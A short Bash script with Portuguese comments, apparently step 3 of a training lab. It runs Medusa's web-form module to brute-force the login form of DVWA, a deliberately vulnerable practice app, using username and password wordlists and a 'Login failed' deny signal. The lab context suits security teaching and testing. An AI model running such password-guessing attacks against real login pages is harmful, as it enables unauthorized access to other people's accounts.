#!/usr/bin/env bash
# Etapa 3 - Automação de tentativas no formulário de login do DVWA (HTTP POST).
# Atenção: o módulo "http" do Medusa é para HTTP Basic Auth. Formulário HTML usa "web-form".
source "$(dirname "$0")/_comum.sh"
ALVO="${1:-}"; validar_alvo "$ALVO"

# FORM        : caminho do formulário (sem a barra inicial, como no exemplo oficial do módulo)
# FORM-DATA   : método?campo_usuario=&campo_senha=&demais_campos
#               O Medusa preenche o 1º campo com o usuário e o 2º com a senha.
# DENY-SIGNAL : texto que aparece quando o login FALHA. Se o texto não aparecer, o Medusa marca sucesso.
registrar dvwa_login_medusa medusa -h "$ALVO" \
  -U "$WL/usuarios-dvwa.txt" -P "$WL/senhas-dvwa.txt" \
  -M web-form \
  -m FORM:"dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 4

echo
echo "Valide no navegador: http://$ALVO/dvwa/login.php"
